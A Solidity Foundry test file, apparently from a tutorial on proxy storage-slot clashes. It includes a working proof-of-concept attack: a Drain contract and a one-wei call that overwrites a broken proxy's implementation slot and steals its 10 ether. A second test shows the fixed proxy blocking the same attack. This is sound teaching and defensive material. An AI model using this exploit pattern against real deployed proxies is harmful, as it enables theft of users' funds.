// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {Jar, Proxy, BrokenProxy, FixedProxy} from "../src/11-StorageClash.sol";

/// The thief's own code. It has to be a contract, because the proxy will run it.
contract Drain {
    function take(address to) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "send failed");
    }
}

contract StorageClashTest is Test {
    Jar private jar = new Jar();
    Drain private drain = new Drain();
    address private thief = makeAddr("thief");

    /// The thief says their name is the address of their contract.
    function giveOneWei(Proxy proxy) private {
        hoax(thief, 1);
        Jar(address(proxy)).give{value: 1}(address(drain));
    }

    function test_broken_proxy_lets_a_name_replace_the_code() public {
        Proxy proxy = new BrokenProxy{value: 10 ether}(address(jar));
        giveOneWei(proxy);
        Drain(address(proxy)).take(thief);
        assertEq(thief.balance, 10 ether + 1);
        emit log_named_decimal_uint("stolen ether", thief.balance - 1, 18);
    }

    function test_fixed_proxy_keeps_its_code_and_its_10_ether() public {
        Proxy proxy = new FixedProxy{value: 10 ether}(address(jar));
        giveOneWei(proxy);
        assertEq(Jar(address(proxy)).lastGiver(), address(drain)); // the jar still works
        vm.expectRevert("call failed");
        Drain(address(proxy)).take(thief);
        assertEq(address(proxy).balance, 10 ether + 1);
        emit log_named_decimal_uint("stolen ether", thief.balance, 18);
    }
}
